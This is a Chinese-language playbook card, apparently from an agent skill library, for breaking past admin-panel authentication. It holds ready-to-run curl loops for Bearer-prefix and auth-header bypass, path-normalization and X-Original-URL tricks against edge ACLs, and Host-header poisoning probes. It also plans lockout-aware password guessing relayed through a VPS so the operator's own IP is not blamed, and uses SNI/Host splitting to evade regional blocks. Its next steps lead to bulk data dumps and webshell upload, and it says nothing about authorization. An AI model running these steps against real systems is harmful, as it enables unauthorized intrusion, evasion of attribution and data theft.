---
name: admin-panel-gate
aliases: ["后台登录口打不动", "接口一直回401", "doc.html能打开后台进不去", "弱口令全试完没进去", "后台闸门在哪一层"]
description: >-
  后台入口闸门工序卡。触发：后台登录口打不动、密码与弱口令全阴、接口稳定回 401、
  /doc.html 却能打开。产出：面板真实性判定 + 闸门定位（边缘/中间件/应用）+ 绕过是否成立的结论。
group: authz
chain_stage: ② 互联网资产权限·后台入口
absorbed:
  - admin-panel-login-gate-analysis
  - admin-auth-middleware-bypass
  - 401-403-bypass
  - admin-panel-edge-bypass
version: 1.0.0
---

# 后台入口闸门（admin panel gate）

## 一、触发信号

- 后台首页/接口稳定回 `401`、`token认证失败`、`请先登录`，登录口还带 AES 参数加密或 2FA。
- 账号枚举、SQLi、12 个弱口令全阴；`/doc.html`、`/v2/api-docs`、`/swagger-resources` 反而能打开。
- 响应是中式信封 `{"code":..,"message":..,"success":..,"total":..}`，带 `total`。
- 后台域名回 `Country Block`、地区限制、openresty 默认 403、空 `000`。
- 只拿到前端静态 bundle（`main.js`/`vendor.js`），根路径与 API 全被挡。

## 二、判据（先把「面板是真的」证掉，再谈绕过）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `gate-confirmed` | 绕过闸门后拿到**业务 JSON**（含 `total`、`data` 数组、真实 id）或一条能保存并读回的写点；对照：同一 URL 不带绕过手法回 401/403 | URL + 手法 + 两侧码/字节/正文片段 |
| `gate-unverified` | 200 但只拿到静态 bundle、登录页 HTML、空壳 SPA（这是「能访问」，不是「进后台」） | 只进台账 |
| `gate-hint` | 状态码或文案翻转（403→401、`token认证失败`→`请输入账号`、`ADMIN_ORIGIN_INVALID`→凭证错误），说明闸门层变了 | 记翻转前后原文 |
| `false-positive` | 200 是 CDN 缓存/默认页；`302` 且 `Location` 为空；所有路径变体回**同一句业务错**（应用层中间件已归一化）；面板是 Mock 壳（所有写 405、表格固定 2–3KB） | 记排除原因 |

硬门槛：**「200」本身不是结论**。要写「打穿」必须给出①哪一层被绕过（贴 code/size/title）②拿到什么文件/凭证/账号③**没拿到什么**（后台会话、shell、root）。

## 三、命令

### 3.1 先证面板真实（真后台 / Mock 壳 / SPA 路由 / 蜜罐）

```bash
export T=<TARGET>            # https://admin.example.com
mkdir -p dump
curl -s -m 15 "$T/admin" -o dump/min.html -w 'root=%{http_code} %{size_download}B\n'
grep -oiE '<title>[^<]*</title>' dump/min.html
for p in /admin/users /admin/orders /admin/settings; do
  curl -s -m 15 "$T$p" -o dump/x.html -w "$p %{http_code} %{size_download}B\n"
  md5sum dump/x.html | cut -c1-8
done
curl -s -X POST -m 15 "$T/admin/settings" -H 'Content-Type: application/json' -d '{}' -o /dev/null -w 'POST settings=%{http_code}\n'
# Host 是否被信任（决定密码重置链接/发信类功能能不能被投毒）
curl -s -m 10 -H 'Host: <COLLAB>' "$T/admin/login" | grep -o '<COLLAB>' | head -3
```

判据：三个子页**同一个 md5 且 2–3KB** = 空壳；所有写回 405 = 只读壳；列表有真实分页/搜索、有 `_token`/CSRF 字段、上传返回真实存储路径 = 真面板。空壳就停手记「read-only panel」，别花轮次「解锁」它。

### 3.2 中间件前缀绕过（十秒探针，先于任何爆破）

```bash
# ① 头名定位：只有正确头名才会让错误文案变化
for h in Authorization token X-Token X-Auth-Token satoken access_token jwt sid; do
  printf '%-14s ' "$h"; curl -s -m 8 -H "$h: 1" "$T/api/account/list" | head -c 70; echo
done
# ② 前缀极端值：很多实现把 "null"/"undefined" 当成合法非空串
for v in x 1 0 null undefined true admin; do
  printf '%-16s ' "Bearer $v"
  curl -s -o /dev/null -m 8 -w '%{http_code} %{size_download}B\n' -H "Authorization: Bearer $v" "$T/api/account/list"
done
```

判读表：

| 现象 | 结论 |
|---|---|
| 任何 `Bearer <非 JWT>` 回 200 | 前缀校验缺失（等价超管）→ 立刻停爆破，转全量 dump |
| 只有 `Bearer ` 前缀生效、裸值无效 | 确实在读前缀 → 别换头名，换值 |
| 换头名后文案变了（如 `token已过期`） | 头名对了，用该头名 + 伪造/泄露值继续 |
| 所有头名同一句 `token认证失败` | 头名不在候选里 → 从 bundle 抄 axios 调用点 |

### 3.3 路径归一矩阵（只绕边缘 ACL，别拿去绕应用中间件）

```bash
export T=<TARGET>; export P=/admin/user/login; export H=<TARGET_HOST>
for u in "$P/" "$P." "$P;/" "$P/./" "//admin/user/login" "/Admin/user/login" \
         "/%61dmin/user/login" "/admin/user/login%2f" "/admin/../admin/user/login" \
         "/api/client/auth/login/../../admin/user/login" "/api/client/..;/admin/user/login"; do
  printf '%-46s ' "$u"
  curl -s --path-as-is -m 10 -o /dev/null -w '%{http_code} %{size_download}B\n' -X POST "https://$H$u"
done
printf '%-46s ' 'X-Original-URL'
curl -s -m 10 -o /dev/null -w '%{http_code} %{size_download}B\n' -H 'X-Original-URL: /admin/user/login' "$T/"
```

命中判据只有一条：**响应体变成业务 JSON**（`{"code":-1,"message":"用户名或密码错误"}`），不是 403/404 也不是框架错误页。全变体回同一句业务错 = 应用层中间件已归一化，该面关闭。`..;/` 常用于 GET 无 body 的情形（绕过前端签名过滤器落到管理端 handler），POST 带 body 会被签名层拦，别指望用它登录。

### 3.4 锁定预算（先算再开跑，一类目标只配一次字典）

```bash
# 安全 oracle：故意让请求停在「目标检查之后、凭据校验之前」（1 位密码 → 长度校验）
curl -s -m 8 -X POST -H 'Content-Type: application/json' -d '{"username":"<REAL_USER>","password":"a"}' \
  "$T/api/login" | head -c 160; echo
# 出口与限速实测：30 发内是否全 401（不是 429）
for i in $(seq 1 30); do
  curl -s -o /dev/null -m 8 -w '%{http_code} ' -X POST -H 'Content-Type: application/json' \
    -d '{"username":"<REAL_USER>","password":"wrong'"$i"'"}' "$T/api/login"
done; echo
```

预算算式：`候选数 × 每发开销 = 总时长`；每出口约 1 发有效校验，每账号每窗口约 5 发。5 发按概率排序：数据库/部署口令 > 项目名+年份 > 运营者昵称+年份 > 上一轮泄露明文。看到 `登录失败次数过多` 就是封禁前摇，第三发基本回 `403 IP 已禁止`。

真开跑把尝试挪到 `<VPS>`（独立出口、本机 IP 不背锅，预算表仍在本地记）：

```bash
ssh <USER>@<VPS> 'for i in $(seq 1 5); do curl -s -o /dev/null -m 8 -w "%{http_code} " \
  -X POST -H "Content-Type: application/json" \
  -d "{\"username\":\"<REAL_USER>\",\"password\":\"cand$i\"}" https://<TARGET_HOST>/api/login; done; echo'
```

### 3.5 SNI/Host 拆分（只在边缘地域/ACL 层有用）

```bash
curl -sk -m 15 -o /dev/null -w 'sibling=%{http_code} %{size_download}B\n' https://agent-web.<BRAND>.tld/
curl -sk --resolve agent-web.<BRAND>.tld:443:<EDGE_IP> -H 'Host: siteadmin.<BRAND>.tld' \
     https://agent-web.<BRAND>.tld/ -o dump/sa.html -w 'split=%{http_code} %{size_download}B\n'
grep -oiE '<title>[^<]*</title>' dump/sa.html
```

方向别搞反：**兄弟域做 SNI，后台名做 Host**。候选 SNI 从 `crt.sh` 的同证书名字里取（`agent-web`/`h5`/`www`/`static`）。失败特征是页头仍是地域文案。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 中间件前缀绕过成立 | 全量 dump 管理面接口 | `bfla-vertical` → `api-bulk-dump` |
| 拿到后台会话/凭证 | 认后六件事 | `admin-console-postauth` |
| 登录口只是 IP/地域闸门 | 出口与白名单 | `admin-egress-allowlist` |
| 后台不在主域 | 兄弟域与 vhost 定位 | `admin-console-discovery` |
| 只能拿静态 bundle | 从 bundle 扒路由与请求形状 | `api-contract-mining` |
| 上传/导入点可写 | 传马 | `webshell-toolkit` |

## 五、常见假阴性

1. **把应用层中间件的 401 拿路径矩阵去绕**：路径在进中间件前就归一化完了，整张矩阵只会回同一句业务错。判据是全变体同一业务 JSON —— 全灭即关面，不跑第二轮。
2. **只跑 GET**：POST-only 的 action 在 Furion/部分 ASP.NET 路由下方法不匹配也回 404，与「不存在」无法区分。一律 GET+POST 双打。
3. **把 302 当成功**：`Location` 为空的 302 不是登录成功；要有菜单 URL 或成功 JSON code。
4. **源站直连不做 Origin 差分**：同一登录接口带 `Origin` 回 `403 不允许跨站后台操作`，**完全不带 Origin 头 → 401 凭证错误**。403 那批一律作废重跑。
5. **统一错误 + 恒定延迟还在等字典**：所有用户名（含不存在的）回同一文案、5 个样本延迟差 <10ms，说明请求在密码比较之前就被拒——闸门不是密码，转 IP/头/注解检查。
6. **把 Mock 壳当战果**：所有写 405、子页固定 2–3KB、上传路径固定假值，记「read-only panel」后转面。

## 六、清理与留痕

- 爆破前记录出口 IP 与试过的账号，锁定的账号列表归档，不再复打。
- 绕过手法逐条落 `evidence/gate-matrix.tsv`（手法/码/字节/正文前 80 字），报告只写成立的那条。
- 任何上传测试文件取回确认后删除；写点改动改回原值。
- 不修改真实管理员密码（要验证持久化走 `admin-console-postauth` 的恢复铁律）。
- 汇报三段固定：①哪层被绕过 ②拿到什么 ③明确写出**没拿到什么**。

## 七、与相邻卡分工

- `admin-egress-allowlist`：闸门是出口 IP/地域时归它，本卡不碰出口预算。
- `admin-console-discovery`：面板根本找不到时归它。
- `bfla-vertical`：进去之后打管理接口的权限。
- `admin-console-postauth`：认证后六件事。
- `401-403-bypass` 的通用变体已吸收在本卡 §3.3；只需路径矩阵时按本卡跑。
